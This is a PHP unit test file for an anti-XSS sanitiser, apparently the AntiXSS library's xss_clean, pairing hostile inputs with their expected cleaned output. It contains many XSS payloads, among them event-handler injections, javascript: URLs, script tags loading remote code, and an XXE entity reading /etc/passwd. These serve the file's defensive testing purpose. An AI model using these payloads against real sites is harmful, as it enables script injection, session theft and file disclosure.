        <!'/*\"/*/'/*/\"/*--></Script><Image SrcSet=K */; OnError=confirm`1` //>
        <iframe/src \/\/onload = prompt(1)
        <x oncut=alert()>x
        <svg onload=write()>";

        $expected = '<A/hREf="">z
        <d3"&lt;"/&lt;">z
        <d3/>z
        <details open >
        &lt;"&gt;/*"/=`&lt;`[confir\\u006d``]&gt;z
        &lt;a href=""&gt;click
        &lt;a &gt;click
        
        &lt;svg/x="&gt;"/
        &lt;--`&lt;img/&gt; --!&gt;
        &lt;svg

        (((confirm)))``x&gt;
        &lt;svg &lt;/"&gt;
        &lt;!--&gt;
        &lt;embed src=//14.rs&gt;
        " src=//15.rs&gt;
        &lt;Image SrcSet=K */;  //&gt;
        &lt;iframe/src \\/\\/
        &lt;x &gt;x
        &lt;svg &gt;';

        static::assertSame($expected, (new AntiXSS())->xss_clean($testString));
    }

    public function testStringReplaceViaRegEx()
    {
        $testString = "<IMG SRC=\"jav&#x09;ascript:alert&rpar;'XSS'&rpar;;\">";

        static::assertSame('<IMG SRC="">', (new AntiXSS())->xss_clean($testString));
    }

    public function testRemoveEvilAttributes()
    {
        // init
        $antiXss = new AntiXSS();

        $testArray = [
            '<IMG SRC=\'vbscript:msgbox("XSS")\'>'                                           => '<IMG SRC=\'vbscript:msgbox("XSS")\'>',
            '<form onsubmit=\'alert(1)\'><input onfocus=alert(2) name=attributes>123</form>' => '<form ><input  name=attributes>123</form>',
            '<Video> <source onerror = "javascript: alert (XSS)">'                           => '<Video> <source >',
        ];

        foreach ($testArray as $test => $expected) {
            static::assertSame($expected, $this->invokeMethod($antiXss, '_remove_evil_attributes', [$test]));
        }

        // ---

        $base64EncodedPostInput = 'DataSet1~PC9TY3JlZW5pbmdQYXRoPg0KPC9TY3JlZW5pbmc+~1~1|DataSet2~GhItU2NyZWVuaW5nUGF0aD4KPC9TY3JlZW5pbmc+~1~1|DataSet3~wvU2NyZWVuaW5nUGF0aD4NCjwvUyZWVuaW5nPg==~1~1|DataSet4~N5c3RWVuaW5nUGF0aD4NCjwvU2NyZWVuaW5nPg==~1~1';
        static::assertSame($base64EncodedPostInput, $this->invokeMethod($antiXss, '_remove_evil_attributes', [$base64EncodedPostInput]));

        // ---

        $testString = '<li FSCommand="bar" style="list-style-image: url(javascript:alert(0))">';

        static::assertSame('<li  >', $antiXss->xss_clean($testString));

        // ---

        $antiXss->removeEvilAttributes(['style', 'FSCommand']);

        static::assertSame('<li FSCommand="bar" style="list-style-image: url((0))">', $antiXss->xss_clean($testString));

        // ---

        // reset
        $antiXss->addEvilAttributes(['style', 'FSCommand']);

        static::assertSame('<li  >', $antiXss->xss_clean($testString));
    }

    public function testHtmlNoXssPerformance()
    {
        $input = 'Modul <b>01 . Titel / Intro</b> kann nicht gelöscht werden, da es noch von folgenden Artikeln genutzt wird:
        <ul>
          <li><a href="index.php?page=content&amp;article_id=2&amp;clang=1&amp;ctype=1">Struktur [2] [de]</a></li>
          <li><a href="index.php?page=content&amp;article_id=2&amp;clang=2&amp;ctype=1">Structure [2] [en]</a></li>
          <li><a href="index.php?page=content&amp;article_id=3&amp;clang=1&amp;ctype=1">Templates [3] [de]</a></li>
          <li><a href="index.php?page=content&amp;article_id=3&amp;clang=2&amp;ctype=1">Templates [3] [en]</a></li>
          <li><a href="index.php?page=content&amp;article_id=4&amp;clang=1&amp;ctype=1">Module [4] [de]</a></li>
          <li><a href="index.php?page=content&amp;article_id=4&amp;clang=2&amp;ctype=1">Modules [4] [en]</a></li><li><a href="index.php?page=content&amp;article_id=13&amp;clang=1&amp;ctype=1">Fehlerseite [13] [de]</a></li>
          <li><a href="index.php?page=content&amp;article_id=13&amp;clang=2&amp;ctype=1">Error page [13] [en]</a></li>
          <li><a href="index.php?page=content&amp;article_id=15&amp;clang=1&amp;ctype=1">Sprachen [15] [de]</a></li>
          <li><a href="index.php?page=content&amp;article_id=15&amp;clang=2&amp;ctype=1">Languages [15] [en]</a></li></ul>
        ';

        for ($i = 0; $i < 2; ++$i) { // keep this loop, for quick performance tests
            static::assertSame($input, (new AntiXSS())->xss_clean($input), 'testing: ' . $input);
        }
    }

    public function testHtmlNoXssFile()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_no_v1.html');
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_no_v1_clean.html');

        static::assertSame(
            \str_replace(["\r\n", "\r"], "\n", $resultString),
            \str_replace(["\r\n", "\r"], "\n", (new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    public function testHtmlXssFile()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v1.html');
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v1_clean.html');

        static::assertSame(
            \str_replace(["\r\n", "\r"], "\n", \trim($resultString)),
            \str_replace(["\r\n", "\r"], "\n", (new AntiXSS())->xss_clean(\trim($testString))),
            'testing: ' . $testString
        );
    }

    public function testIssue115()
    {
        $antiXss = new AntiXSS();
        static::assertSame('/*alert&#40;*/alert&#40;1/*&#41;*/&#41;', $antiXss->xss_clean('/*alert(*/alert(1/*)*/)'));
    }

    public function testIssue103()
    {
        $antiXss = new AntiXSS();
        $htmlWithPercentEncodedUrl = '<a href="https://example.com?34167-%C3%9Cbersicht">text</a>';

        static::assertSame($htmlWithPercentEncodedUrl, $antiXss->xss_clean($htmlWithPercentEncodedUrl));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testIssue114()
    {
        $safeUrls = [
            "<a href='https://www.history.com'>...</a>",
            "<a href='https://www.geolocation.com'>...</a>",
            "<a href='https://example.com/history.back'>history path</a>",
            "<a href='https://example.com/path/location.map'>location path</a>",
            "<a href='http://google.com/Document.aspx?go=history.back'>query parameter with history.back</a>",
            "<a href='//history.com/path'>protocol relative</a>",
            "<a href='/history.back'>relative path</a>",
            "<a href='location.href#top'>href with dot notation and fragment</a>",
        ];

        foreach ($safeUrls as $safeUrl) {
            $antiXss = new AntiXSS();
            static::assertSame($safeUrl, $antiXss->xss_clean($safeUrl), 'testing: ' . $safeUrl);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $safeUrl);
        }

        $blockedUrls = [
            "<a href='javascript:alert(1)'>...</a>"        => "<a href=''>...</a>",
            '<a href="javascript:history.back()">x</a>'    => '<a href="">x</a>',
            "<a href='document.cookie'>cookie</a>"         => "<a href=''>cookie</a>",
            "<a href='https://history.com:alert(1)'>x</a>" => '<a href=\'\'>x</a>',
        ];

        foreach ($blockedUrls as $blockedUrl => $expectedUrl) {
            $antiXss = new AntiXSS();
            static::assertSame($expectedUrl, $antiXss->xss_clean($blockedUrl), 'testing: ' . $blockedUrl);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $blockedUrl);
        }
    }

    public function testIssue114SafeSrcUrls()
    {
        $safeUrls = [
            '<img src="https://example.com/history.back.png" />',
            '<img src="https://example.com/path/location.map" />',
            '<img src = "https://example.com/history.back.png" />',
            '<img src="/history.back.png" />',
        ];

        foreach ($safeUrls as $safeUrl) {
            $antiXss = new AntiXSS();
            static::assertSame($safeUrl, $antiXss->xss_clean($safeUrl), 'testing: ' . $safeUrl);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $safeUrl);
        }
    }

    public function testIssue114WhitespaceAroundEqualsDoesNotBypassBlocking()
    {
        $blockedUrls = [
            '<a href = "javascript:alert(1)">...</a>' => '<a href = "">...</a>',
            '<img src = "javascript:alert(1)" />'     => '<img src = "" />',
            '<img src = "document.cookie" />'         => '<img src = "" />',
        ];

        foreach ($blockedUrls as $blockedUrl => $expectedUrl) {
            $antiXss = new AntiXSS();
            static::assertSame($expectedUrl, $antiXss->xss_clean($blockedUrl), 'testing: ' . $blockedUrl);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $blockedUrl);
        }
    }
    
    public function testIssue113()
    {
        $antiXss = new AntiXSS();
        $value = "Eva L'Host";
        $cleaned = $antiXss->xss_clean($value);
        static::assertSame($value, $cleaned);
    }
    
    public function testIssue111()
    {
        $html = <<<HTML
<video controls="controls" width="300" height="150">
<source src="https://leonardo.osnova.io/49ab16a3-64a6-505e-97f1-34c83f122a49/-/preview/700/-/format/webp/"/>
<source src="https://leonardo.osnova.io/49ab16a3-64a6-505e-97f1-34c83f122a49/-/preview/700/-/format/webp/" />
</video>
HTML;

        $antiXss = new AntiXSS();
        $antiXss->removeEvilHtmlTags(['video', 'source']);
        static::assertSame($html, $antiXss->xss_clean($html));
        static::assertSame(false, $antiXss->isXssFound());
    }
    
    public function testIssue58()
    {
        $testString = '<AWACS>
    <HEADER>
        <SERVICE_ID>BLAH1</SERVICE_ID>
        <DATASOURCE>BLAH2</DATASOURCE>
        <KEY>BLAH3</KEY>
    </HEADER>
    <DATA>
        <REQUEST>
            <FUNCTION NAME="function">
                <PARAM NAME="select">
                    <RELATIES>
                        <RELATIE>
                            <PK />
                            <L NR="55" />
                        </RELATIE>
                        <WHERE TOP="55"/>
                    </RELATIES>
                </PARAM>
            </FUNCTION>
        </REQUEST>
    </DATA>
</AWACS>';

        $antiXSS = new AntiXSS();
        static::assertSame($testString, $antiXSS->xss_clean($testString));
    }

    public function testHtmlXssFileIssue41()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_issue_sample_post_small.html');
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_issue_sample_post_small.html');

        static::assertSame(
            \str_replace(["\r\n", "\r"], "\n", \trim($resultString)),
            \str_replace(["\r\n", "\r"], "\n", \html_entity_decode((new AntiXSS())->xss_clean(\trim($testString)))),
            'testing: ' . $testString
        );
    }

    public function testSvgXssFileV1()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v1.svg');
        if (\PHP_VERSION_ID < 80100) {
            $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v1_clean.svg');
        } elseif (\PHP_VERSION_ID < 80300) {
            $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v1_clean_php81.svg');
        } else {
            $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v1_clean_php83.svg');
        }

        static::assertSame(
            \str_replace(["\n\r", "\r\n", "\n"], "\n", $resultString),
            \str_replace(["\n\r", "\r\n", "\n"], "\n", (new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    public function testAwesomeXssCollection()
    {
        $testString = '
        <details open ontoggle=confirm()>
        <script y="><">/*<script* */prompt()</script
        <w="/x="y>"/ondblclick=`<`[confir\u006d``]>z
        <a href="javascript%26colon;alert(1)">click
        <script/"<a"/src=data:=".<a,[8].some(confirm)>
        <svg/x=">"/onload=confirm()//
        <--`<img/src=` onerror=confirm``> --!>
        <svg%0Aonload=%09((pro\u006dpt))()//
        <sCript x>(((confirm)))``</scRipt x>
        <svg </onload ="1> (_=prompt,_(1)) "">
        <!--><script src=//14.rs>
        <embed src=//14.rs>
        <script x=">" src=//15.rs></script>
        <!\'/*"/*/\'/*/"/*--></Script><Image SrcSet=K */; OnError=confirm`1` //>
        <iframe/src \/\/onload = prompt(1)
        <x oncut=alert()>x
        <svg onload=write()>
        ';

        $resultStringOrig = '
        <details open >
        &lt;"&gt;/*"/=`&lt;`[confir\\u006d``]&gt;z
        &lt;a href=""&gt;click
        
        &lt;svg/x="&gt;"/
        &lt;--`&lt;img/&gt; --!&gt;
        &lt;svg

        (((confirm)))``x&gt;
        &lt;svg &lt;/"&gt;
        &lt;!--&gt;
        &lt;embed src=//14.rs&gt;
        " src=//15.rs&gt;
        &lt;Image SrcSet=K */;  //&gt;
        &lt;iframe/src \\/\\/
        &lt;x &gt;x
        &lt;svg &gt;
        ';

        static::assertSame(
            $resultStringOrig,
            (new AntiXSS())->xss_clean($testString),
            'testing: ' . $testString
        );

        static::assertSame(
            [
                0  => '',
                1  => '        <details open >',
                2  => '        &lt;"&gt;/*',
                3  => '        <w="/x="y>"/>z',
                4  => '        <a href="">click',
                5  => '        ',
                6  => '        &lt;svg/x="&gt;"/',
                7  => '        &lt;--`&lt;img/&gt; --!&gt;',
                8  => "        &lt;svg\n",
                9  => '        (((confirm)))``x>',
                10 => '        &lt;svg &lt;/"&gt;',
                11 => '        &lt;!-->',
                12 => '        &lt;embed src=//14.rs&gt;',
                13 => '        " src=//15.rs>',
                14 => '        <Image SrcSet=K */;  //>',
                15 => '        &lt;iframe/src \/\/',
                16 => '        <x >x',
                17 => '        &lt;svg &gt;',
                18 => '        ',
            ],
            (new AntiXSS())->xss_clean(\explode("\n", $testString)),
            'testing: ' . $testString
        );
    }

    public function testSpecialString()
    {
        $str = '*/"<j"-alert(9)<!-- onclick=location=innerHTML+previousSibling.
nodeValue+outerHTML>javascript:/*click me';

        $str = (new AntiXSS())->xss_clean($str);

        static::assertSame('*/"<j"-alert&#40;9&#41;&lt;!-- 
nodeValue+outerHTML>/*click me', $str);
    }

    public function testAllowIframe()
    {
        // init
        $antiXss = new AntiXSS();

        $testString = '
    <video autoplay="autoplay" controls="controls" width="640" height="360"> <source src="http://clips.vorwaerts-gmbh.de/VfE_html5.mp4" type="video/mp4" /> <source src="http://clips.vorwaerts-gmbh.de/VfE.webm" type="video/webm" /> <source src="http://clips.vorwaerts-gmbh.de/VfE.ogv" type="video/ogg" /> <img title="No video playback capabilities, please download the video below" src="/poster.jpg" alt="Big Buck Bunny" width="640" height="360"> </video>
<p><strong>Download Video:</strong> Closed Format: <a href="http://clips.vorwaerts-gmbh.de/big_buck_bunny.mp4">"MP4"</a> Open Format: <a href="http://clips.vorwaerts-gmbh.de/big_buck_bunny.ogv">"OGG"</a> / <a href="http://clips.vorwaerts-gmbh.de/big_buck_bunny.webm">"WebM"</a></p>

<iframe width="560" height="315" src="https://www.youtube.com/embed/YE7VzlLtp-4?rel=0&amp;controls=0&amp;showinfo=0" frameborder="0" allowfullscreen></iframe>
    ';

        $resultStringOrig = '
    &lt;video autoplay="autoplay" controls="controls" width="640" height="360"&gt; &lt;source src="http://clips.vorwaerts-gmbh.de/VfE_html5.mp4" type="video/mp4" /&gt; &lt;source src="http://clips.vorwaerts-gmbh.de/VfE.webm" type="video/webm" /&gt; &lt;source src="http://clips.vorwaerts-gmbh.de/VfE.ogv" type="video/ogg" /&gt; <img title="No video playback capabilities, please download the video below" src="/poster.jpg" alt="Big Buck Bunny" width="640" height="360"> &lt;/video&gt;
<p><strong>Download Video:</strong> Closed Format: <a href="http://clips.vorwaerts-gmbh.de/big_buck_bunny.mp4">"MP4"</a> Open Format: <a href="http://clips.vorwaerts-gmbh.de/big_buck_bunny.ogv">"OGG"</a> / <a href="http://clips.vorwaerts-gmbh.de/big_buck_bunny.webm">"WebM"</a></p>

&lt;iframe width="560" height="315" src="https://www.youtube.com/embed/YE7VzlLtp-4?rel=0&amp;controls=0&amp;showinfo=0" frameborder="0" allowfullscreen&gt;&lt;/iframe&gt;
    ';

        static::assertSame(
            $resultStringOrig,
            $antiXss->xss_clean($testString),
            'testing: ' . $testString
        );

        $antiXss->removeEvilHtmlTags(['video', 'source', 'iframe']);

        $resultString = '
    <video autoplay="autoplay" controls="controls" width="640" height="360"> <source src="http://clips.vorwaerts-gmbh.de/VfE_html5.mp4" type="video/mp4" /> <source src="http://clips.vorwaerts-gmbh.de/VfE.webm" type="video/webm" /> <source src="http://clips.vorwaerts-gmbh.de/VfE.ogv" type="video/ogg" /> <img title="No video playback capabilities, please download the video below" src="/poster.jpg" alt="Big Buck Bunny" width="640" height="360"> </video>
<p><strong>Download Video:</strong> Closed Format: <a href="http://clips.vorwaerts-gmbh.de/big_buck_bunny.mp4">"MP4"</a> Open Format: <a href="http://clips.vorwaerts-gmbh.de/big_buck_bunny.ogv">"OGG"</a> / <a href="http://clips.vorwaerts-gmbh.de/big_buck_bunny.webm">"WebM"</a></p>

<iframe width="560" height="315" src="https://www.youtube.com/embed/YE7VzlLtp-4?rel=0&amp;controls=0&amp;showinfo=0" frameborder="0" allowfullscreen></iframe>
    ';

        static::assertSame(
            $resultString,
            $antiXss->xss_clean($testString),
            'testing: ' . $testString
        );

        static::assertSame(
            '<iframe width="560"  height="315" src="https://www.youtube.com/embed/foobar?rel=0&controls=0&showinfo=0" frameborder="0" allowfullscreen></iframe>',
            $antiXss->xss_clean('<iframe width="560" onclick="alert(\'xss\')" height="315" src="https://www.youtube.com/embed/foobar?rel=0&controls=0&showinfo=0" frameborder="0" allowfullscreen></iframe>')
        );

        // ---

        // reset
        $antiXss->addEvilHtmlTags(['video', 'source', 'iframe']);

        static::assertSame(
            $resultStringOrig,
            $antiXss->xss_clean($testString),
            'testing: ' . $testString
        );
    }

    public function testSvgXssFileV2()
    {
        // PDF-based polyglots through SVG images
        //
        // http://blog.mindedsecurity.com/2015/08/pdf-based-polyglots-through-svg-images.html

        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v2.svg');
        $testString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $testString);
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v2_clean.svg');
        $resultString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $resultString);

        static::assertSame(
            $resultString,
            \html_entity_decode((new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    public function testSvgXssFileV3()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v3.svg');
        $testString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $testString);
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v3_clean.svg');
        $resultString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $resultString);

        static::assertSame(
            $resultString,
            \html_entity_decode((new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    public function testXssFileV3()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v3.html');
        $testString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $testString);
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v3_clean.html');
        $resultString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $resultString);

        static::assertSame(
            $resultString,
            \str_replace(["\n\r", "\r\n", "\n"], "\n", (new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    public function testXssFileV4()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v4.html');
        $testString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $testString);
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v4_clean.html');
        $resultString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $resultString);

        static::assertSame(
            $resultString,
            \str_replace(["\n\r", "\r\n", "\n"], "\n", (new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    public function testXssFileV5()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v5.html');
        $testString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $testString);
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/xss_v5_clean.html');
        $resultString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $resultString);

        static::assertSame(
            $resultString,
            \str_replace(["\n\r", "\r\n", "\n"], "\n", (new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    public function testNonXssFile()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/base64_image.html');
        $testString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $testString);
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/base64_image.html');
        $resultString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $resultString);

        static::assertSame(
            $resultString,
            \str_replace(["\n\r", "\r\n", "\n"], "\n", (new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    public function testNonXssBigFile()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/base64_image_big.html');
        $testString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $testString);
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/base64_image_big.html');
        $resultString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $resultString);

        static::assertSame(
            $resultString,
            \str_replace(["\n\r", "\r\n", "\n"], "\n", (new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    public function testPerformanceIssue()
    {
        $testString = UTF8::file_get_contents(__DIR__ . '/fixtures/image.html');
        $testString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $testString);
        $resultString = UTF8::file_get_contents(__DIR__ . '/fixtures/image_clean.html');
        $resultString = \str_replace(["\n\r", "\r\n", "\n"], "\n", $resultString);

        static::assertSame(
            $resultString,
            \str_replace(["\n\r", "\r\n", "\n"], "\n", (new AntiXSS())->xss_clean($testString)),
            'testing: ' . $testString
        );
    }

    /**
     * The attribute patterns of "_decode_entity()" and "_filter_attributes()" must not start at every char of a long
     * attribute name, unquoted value or whitespace run: each start read the rest of it (quadratic runtime, > 20
     * seconds for each of these 40 KB tags).
     *
     * INFO: only the PCRE interpreter is affected ("pcre.jit=0") and PHP caches compiled patterns, so this needs a
     *       fresh process
     *
     * @runInSeparateProcess
     *
     * @preserveGlobalState disabled
     *
     * @return void
     */
    #[\PHPUnit\Framework\Attributes\RunInSeparateProcess]
    #[\PHPUnit\Framework\Attributes\PreserveGlobalState(false)]
    public function testAttributeRegexIsNotQuadraticWithoutPcreJit()
    {
        $longName = \str_repeat('x', 40000);
        $longWhitespace = \str_repeat(' ', 40000);

        $testArray = [
            // "_decode_entity()": attribute name + unquoted attribute value
            '<b ' . $longName . '=1>bold</b>'                  => '<b ' . $longName . '=1>bold</b>',
            '<b title=' . $longName . ' id="1">bold</b>'       => '<b title=' . $longName . ' id="1">bold</b>',
            // + "_filter_attributes()": attribute name + whitespace before the attribute name
            '<a ' . $longName . '=1>bold</a>'                  => '<a ' . $longName . '=1>bold</a>',
            '<a x' . $longWhitespace . 'y=1>bold</a>'          => '<a x' . $longWhitespace . 'y=1>bold</a>',
            '<a ' . $longName . '="1">bold</a>'                => '<a ' . $longName . '="1">bold</a>',
            '<a x' . $longWhitespace . 'y="1">bold</a>'        => '<a x' . $longWhitespace . 'y="1">bold</a>',
            // ... with a ";", so that only the quoted attributes are kept
            '<a ' . $longName . '=;>bold</a>'                  => '<a >bold</a>',
            '<a x' . $longWhitespace . 'y=;>bold</a>'          => '<a >bold</a>',
            '<a x' . $longWhitespace . 'y="1" z=;>bold</a>'    => '<a ' . $longWhitespace . 'y="1">bold</a>',
            // the quoted attributes are still found from the first char of the name / of the whitespace before it
            '<a  href="x"  title="y" data-x=; >z</a>'          => '<a  href="x"  title="y">z</a>',
            '<a ?x="1" xx=2 -y="2" z=\"3\">z</a>'              => '<a x="1" -y="2" z=\"3\">z</a>',
            '<b x="1"y="2" z=\'3\'>x</b>'                      => '<b x="1"y="2" z=\'3\'>x</b>',
            '<img src="a.png"  alt="é ü" width=; height="1">'  => '<img src="a.png"  alt="é ü" height="1">',
        ];

        $originalJit = \ini_get('pcre.jit');
        \ini_set('pcre.jit', '0');

        try {
            foreach ($testArray as $before => $after) {
                $start = \microtime(true);
                $result = (new AntiXSS())->xss_clean($before);
                $duration = \microtime(true) - $start;

                static::assertSame($after, $result, 'testing: ' . \substr($before, 0, 50));
                static::assertLessThan(5.0, $duration, 'testing: ' . \substr($before, 0, 50));
            }
        } finally {
            if ($originalJit !== false) {
                \ini_set('pcre.jit', (string) $originalJit);
            }
        }
    }

    public function testUrls()
    {
        $testArray = [
            "<a href=\"https://sellercentral.amazon.com/gp/change-password/change-password-em ail.html?errorMessage=I'm%20sorry,%20the%20Password%20Assistance%20pag e%20is%20temporarily%20unavailable.%20%20Please%20try%20again%20in%201 5%2\">test</a>" => "<a href=\"https://sellercentral.amazon.com/gp/change-password/change-password-em ail.html?errorMessage=I'm%20sorry,%20the%20Password%20Assistance%20pag e%20is%20temporarily%20unavailable.%20%20Please%20try%20again%20in%201 5%2\">test</a>",
            "https://sellercentral.amazon.com/gp/change-password/change-password-em ail.html?errorMessage=I'm%20sorry,%20the%20Password%20Assistance%20pag e%20is%20temporarily%20unavailable.%20%20Please%20try%20again%20in%201 5%2"                      => "https://sellercentral.amazon.com/gp/change-password/change-password-em ail.html?errorMessage=I'm%20sorry,%20the%20Password%20Assistance%20pag e%20is%20temporarily%20unavailable.%20%20Please%20try%20again%20in%201 5%2",
            'http://www.amazon.com/script-alert-product-document-cookie/dp/B003H777 5E/ref=sr_1_3?s=gateway&amp;ie=UTF8&amp;qid=1285870078&amp;sr=8-3'                                                                                                      => 'http://www.amazon.com/script-alert-product-document-cookie/dp/B003H777 5E/ref=sr_1_3?s=gateway&amp;ie=UTF8&amp;qid=1285870078&amp;sr=8-3',
            'https://acme.com/i-ker/kiado+lakas/tegla-epitesu-lakas/budapest+1+kerulet+batthyany+ter/123454'                                                                                                                                                => 'https://acme.com/i-ker/kiado+lakas/tegla-epitesu-lakas/budapest+1+kerulet+batthyany+ter/123454',
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, (new AntiXSS())->xss_clean($before), 'testing: ' . $before);
        }
    }

    public function testXmlInjection()
    {
        // XXE injection | http://phpsecurity.readthedocs.org/en/latest/Injection-Attacks.html#xml-injection

        $testArray = [
            '<!DOCTYPE foo [<!ENTITY xxe7eb97 SYSTEM "file:///etc/passwd"> ]>' => '&lt;!DOCTYPE foo [&lt;!ENTITY xxe7eb97 SYSTEM "file:///etc/passwd"> ]>',
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, (new AntiXSS())->xss_clean($before), 'testing: ' . $before);
        }
    }

    public function testScriptEncoding()
    {
        // https://www.owasp.org/index.php/Testing_for_Cross_site_scripting#Black_Box_testing_and_example

        $testArray = [
            '<script src=http://www.example.com/malicious-code.js></script>'                             => '',
            '%3cscript src=http://www.example.com/malicious-code.js%3e%3c/script%3e'                     => '',
            "\x3cscript src=http://www.example.com/malicious-code.js\x3e\x3c/script\x3e"                 => '',
            "'`\"><\x3Cscript>javascript:alert(1)</script>'`\"><\x00script>javascript:alert(1)</script>" => '\'`">&lt;\'`"&gt;',
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, (new AntiXSS())->xss_clean($before), 'testing: ' . $before);
        }
    }

    public function testScriptEncodingSetsXssFlagForHexEscapedScriptTag()
    {
        $antiXss = new AntiXSS();
        $harmfulString = "\x3cscript src=http://www.example.com/malicious-code.js\x3e\x3c/script\x3e";

        static::assertSame('', $antiXss->xss_clean($harmfulString));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testOnError()
    {
        $testArray = [
            '<img src=1 href=1 onerror="javascript:alert(1)"></img>'                              => '<img  ></img>',
            '<audio src=1 href=1 onerror="javascript:alert(1)"></audio>'                          => '&lt;audio  &gt;&lt;/audio&gt;',
            '<video src=1 href=1 onerror="javascript:alert(1)"></video>'                          => '&lt;video  &gt;&lt;/video&gt;',
            '<body src=1 href=1 onerror="javascript:alert(1)"></body>'                            => '&lt;body src=1 href=1 &gt;&lt;/body&gt;',
            '<image src=1 href=1 onerror="javascript:alert(1)"></image>'                          => '<image src=1 href=1 ></image>',
            '<object src=1 href=1 onerror="javascript:alert(1)"></object>'                        => '&lt;object src=1 href=1 &gt;&lt;/object&gt;',
            '<script src=1 href=1 onerror="javascript:alert(1)"></script>'                        => '',
            '< /  script src=1 href=1 onerror="javascript:alert(1)"></script>'                    => 'src=1 href=1 ="(1)">',
            '<svg onResize svg onResize="javascript:javascript:alert(1)"></svg onResize>'         => '&lt;svg onResize svg &gt;&lt;/svg onResize&gt;',
            '<svg onResize=alert() svg onResize="javascript:javascript:alert(1)"></svg onResize>' => '&lt;svg  svg &gt;&lt;/svg onResize&gt;',
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, (new AntiXSS())->xss_clean($before), 'testing: ' . $before);
        }
    }

    public function testSvgXss()
    {
        $testArray = [
            '<?xml version="1.0" standalone="no"?><!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg"><polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/><script type="text/javascript">alert(\'This app is probably vulnerable to XSS attacks!\');</script></svg>'                                                                                                                                                                                 => '&lt;?xml version="1.0" standalone="no"?&gt;&lt;!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">&lt;svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg"&gt;<polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/>alert&#40;\'This app is probably vulnerable to XSS attacks!\'&#41;;&lt;/svg&gt;',
            'http://vulnerabledomain.com/xss.php?x=%3Csvg%3E%3Cuse%20height=200%20width=200%20xlink:href=%27http://vulnerabledomain.com/xss.php?x=%3Csvg%20id%3D%22rectangle%22%20xmlns%3D%22http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%22%20xmlns%3Axlink%3D%22http%3A%2F%2Fwww.w3.org%2F1999%2Fxlink%22%20%20%20%20width%3D%22100%22%20height%3D%22100%22%3E%3Ca%20xlink%3Ahref%3D%22javascript%3Aalert%28location%29%22%3E%3Crect%20class%3D%22blue%22%20x%3D%220%22%20y%3D%220%22%20width%3D%22100%22%20height%3D%22100%22%20%2F%3E%3C%2Fa%3E%3C%2Fsvg%3E%23rectangle%27/%3E%3C/svg%3E'                  => 'http://vulnerabledomain.com/xss.php?x=&lt;svg&gt;<use height=200 width=200 />&lt;/svg&gt;',
